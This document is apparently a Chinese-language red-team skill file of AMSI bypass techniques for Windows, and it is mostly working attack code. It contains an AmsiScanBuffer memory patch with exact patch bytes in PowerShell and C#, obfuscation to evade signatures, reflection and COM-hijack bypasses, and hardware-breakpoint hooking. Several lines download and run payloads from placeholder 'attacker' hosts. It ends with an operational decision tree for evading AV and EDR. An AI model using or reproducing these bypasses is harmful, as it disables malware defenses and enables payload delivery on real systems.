# AMSI 绕过技术 — 详细模式

> **加载判据**：当你需要详细的 AMSI 绕过代码模式、PowerShell 专属绕过、.NET AMSI 绕过以及 Constrained Language Mode 逃逸时加载。
## 1. AMSI 架构

```
PowerShell / .NET / VBScript / JScript
        │
        ▼
    amsi.dll（加载于进程内）
        │
        ├── AmsiInitialize()    → 创建 AMSI 上下文
        ├── AmsiOpenSession()   → 打开扫描会话
        ├── AmsiScanBuffer()    → 扫描内容 ← 主要目标
        ├── AmsiScanString()    → 扫描字符串
        └── AmsiCloseSession()  → 关闭会话
        │
        ▼
    AV 引擎（Windows Defender / 第三方）
        │
        ▼
    AMSI_RESULT（干净 / 恶意 / 未检出）
```

**关键洞察**：把 `AmsiScanBuffer` 补丁为始终返回"干净"，即可绕过所有启用了 AMSI 的扫描。
## 2. 内存补丁 — AmsiScanBuffer

### 原理

覆盖 `AmsiScanBuffer` 的头部字节，使其立即返回 `AMSI_RESULT_CLEAN`（0）。

### PowerShell 实现（混淆）

```powershell
# 基础模式 —— 变量名每次使用都必须随机化
$a = [Ref].Assembly.GetTypes() | ? { $_.Name -like "*siUtils" }
$b = $a.GetFields('NonPublic,Static') | ? { $_.Name -like "*Context" }
# ... 补丁逻辑因实现而异

# 实际补丁会向 AmsiScanBuffer 写入字节：
# x64：mov eax, 0x80070057 (E_INVALIDARG); ret
# 字节：B8 57 00 07 80 C3
```

### C# 实现

```csharp
// 获取 amsi.dll 句柄与 AmsiScanBuffer 地址
IntPtr amsiDll = LoadLibrary("amsi.dll");
IntPtr amsiScanBufferAddr = GetProcAddress(amsiDll, "AmsiScanBuffer");

// 将内存保护改为可写
VirtualProtect(amsiScanBufferAddr, (UIntPtr)6, 0x40, out uint oldProtect);

// 补丁：mov eax, 0x80070057; ret（返回 E_INVALIDARG）
byte[] patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
Marshal.Copy(patch, 0, amsiScanBufferAddr, patch.Length);

// 恢复内存保护
VirtualProtect(amsiScanBufferAddr, (UIntPtr)6, oldProtect, out _);
```

### 补丁的混淆手法

```powershell
# 避免出现字符串 "AmsiScanBuffer"（它本身就会被标记）：

# XOR 混淆
$xorKey = 0x42
$encBytes = [byte[]]@(0x23,0x2F,0x31,...) # XOR 加密后的函数名

# Base64 拆分
$p1 = "Am"; $p2 = "si"; $p3 = "Sc"; $p4 = "anBuf"; $p5 = "fer"
$funcName = "$p1$p2$p3$p4$p5"

# 字符串反转
$rev = "reffuBnacSimA"
$funcName = -join ($rev[-1..-($rev.Length)])
```## 3. 基于反射的绕过

### 设置 amsiInitFailed

```powershell
# 通过反射强制 AMSI 初始化失败
# 字段名与类名需混淆，因为它们会被标记
$t = [Ref].Assembly.GetType(('System.Management.Automation.{0}' -f ('Am','siUtils' -join '')))
$f = $t.GetField(('am','siIn','itFailed' -join ''), 'NonPublic,Static')
$f.SetValue($null, $true)
# 之后所有 AMSI 扫描都会跳过（认为初始化"已失败"）
```

### 通过会话状态禁用 AMSI

```powershell
# 从会话中移除 AMSI provider
$utils = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$field = $utils.GetField('amsiSession', 'NonPublic,Static')
$session = $field.GetValue($null)
# 将会话置空 → AMSI 没有可用的活动会话进行扫描
```## 4. PowerShell 专属绕过

### PowerShell v2 降级

```cmd
# 若安装了 .NET Framework 2.0/3.5，PS v2 不带 AMSI
powershell -Version 2 -Command "IEX (New-Object Net.WebClient).DownloadString('http://attacker/payload.ps1')"

# 检查 v2 是否可用
reg query "HKLM\SOFTWARE\Microsoft\NET Framework Setup\NDP\v2.0.50727"
```

### PowerShell Runspace（绕过脚本块日志 + AMSI）

```csharp
// C# —— 创建不带 AMSI 的 PowerShell runspace
using System.Management.Automation;
using System.Management.Automation.Runspaces;

Runspace rs = RunspaceFactory.CreateRunspace();
rs.Open();
// 在该 runspace 中打 AMSI 补丁
PowerShell ps = PowerShell.Create();
ps.Runspace = rs;
ps.AddScript("whoami");
var results = ps.Invoke();
```

### Constrained Language Mode 绕过

```powershell
# 检查当前语言模式
$ExecutionContext.SessionState.LanguageMode

# 绕过 1：PowerShell v2（v2 无 CLM）
powershell -Version 2

# 绕过 2：从非托管代码启动（C++/C# loader）
# CLM 按进程强制；非托管 loader 可创建不受限的 runspace

# 绕过 3：WDAC/AppLocker 配置错误
# 在允许路径下找一个可写目录 → 从那里执行
```## 5. .NET AMSI 绕过

### 程序集内绕过（在工具执行之前）

```csharp
// 在加载目标 .NET 工具之前先补丁 AmsiScanBuffer
static void PatchAmsi()
{
    IntPtr lib = LoadLibrary("amsi.dll");
    IntPtr addr = GetProcAddress(lib, "AmsiScanBuffer");

    uint oldProtect;
    VirtualProtect(addr, (UIntPtr)6, 0x40, out oldProtect);

    // mov eax, 0x80070057 (E_INVALIDARG); ret
    Marshal.Copy(new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }, 0, addr, 6);

    VirtualProtect(addr, (UIntPtr)6, oldProtect, out _);
}

// 在 Assembly.Load() 加载目标工具之前调用 PatchAmsi()
PatchAmsi();
byte[] toolBytes = DownloadAndDecrypt("https://attacker/tool.enc");
Assembly.Load(toolBytes).EntryPoint.Invoke(null, new object[] { args });
```

### VBScript/JScript AMSI 绕过

```vbscript
' VBScript —— WScript.Shell 执行（AMSI 未必覆盖所有代码路径）
Set shell = CreateObject("WScript.Shell")
shell.Run "cmd.exe /c whoami", 0, True
```

### Office 宏 AMSI 绕过

```vba
' Office 365+ 中 VBA 宏会被 AMSI 扫描
' 绕过：直接调用 Win32 API（VirtualAlloc + RtlMoveMemory + CreateThread）
' AMSI 扫描的是 VBA 源码，而非运行时的 API 调用

Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (...)
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (...)
Private Declare PtrSafe Function CreateThread Lib "kernel32" (...)
```## 6. 基于 COM 的 AMSI 绕过

### AMSI COM 服务器劫持

AMSI 使用一个 COM 对象（CLSID `{fdb00e52-a214-4aa1-8fba-4357bb0072ec}`）。重定向该对象即可禁用 AMSI。

```cmd
# 创建注册表重定向（按用户，无需管理员）
reg add "HKCU\Software\Classes\CLSID\{fdb00e52-a214-4aa1-8fba-4357bb0072ec}\InProcServer32" /ve /d "C:\temp\fake_amsi.dll" /f

# fake_amsi.dll 导出 AmsiScanBuffer，返回 S_OK + AMSI_RESULT_CLEAN
```## 7. 硬件断点绕过

使用硬件断点拦截 `AmsiScanBuffer`，而不修改内存。

```csharp
// 在 AmsiScanBuffer 上设置硬件断点
// 命中时：异常处理器把返回值改为 AMSI_RESULT_CLEAN
// 优势：不修改内存 → 绕过完整性检查

CONTEXT ctx = new CONTEXT { ContextFlags = CONTEXT_DEBUG_REGISTERS };
ctx.Dr0 = (ulong)amsiScanBufferAddr;  // 断点地址
ctx.Dr7 = 0x00000001;                  // 启用 DR0
SetThreadContext(hThread, ref ctx);

// 向量化异常处理器把 RAX（返回值）改为 0
AddVectoredExceptionHandler(1, ExceptionHandler);
```

**优势**：无需代码补丁，可通过部分 EDR 使用的内存完整性检查。
## 8. AMSI 绕过决策树

```
需要绕过 AMSI
│
├── PowerShell 载荷？
│   ├── 有 .NET 2.0 可用？
│   │   └── PS v2 降级（最简单，v2 无 AMSI）（§4）
│   ├── 能运行 C# loader？
│   │   └── 在启动 PS 前用 C# 补丁 AmsiScanBuffer（§2）
│   ├── 需要纯 PowerShell 绕过？
│   │   ├── 反射：设置 amsiInitFailed（§3）
│   │   ├── 内存补丁 AmsiScanBuffer（§2）
│   │   └── 混淆所有触发字符串
│   └── 绕过手法被 AV 检出？
│       ├── 硬件断点法（§7）
│       └── COM 服务器劫持（§6）
│
├── .NET 程序集（C# 工具）？
│   ├── AMSI 会扫描 Assembly.Load？
│   │   ├── 加载前先补丁 AMSI（§5）
│   │   ├── ETW 绕过以隐藏加载事件
│   │   └── 用 Donut 转为 shellcode（彻底避开 .NET AMSI）
│   └── CLM 阻止执行？
│       ├── PS v2 降级（§4）
│       └── 非托管 loader（C++/C# P/Invoke）
│
├── VBScript / JScript？
│   ├── AMSI 会扫描脚本内容 → 重度混淆
│   └── 用 WScript.Shell 执行（AMSI 覆盖较少）
│
├── Office 宏？
│   ├── VBA AMSI 绕过：直接调用 Win32 API（§5）
│   └── 混淆宏源码
│
├── 需要串联多种 AMSI 绕过？
│   └── 1. 混淆字符串 → 2. 补丁 AMSI → 3. 加载载荷
│       （每一层都增加抗检能力）
│
└── EDR 检测到绕过行为本身？
    ├── 每次行动更换绕过方法
    ├── 使用硬件断点（不修改内存）（§7）
    ├── 自行开发绕过（改造已知模式）
    └── 考虑改用无文件 Living-off-the-Land 手法
```
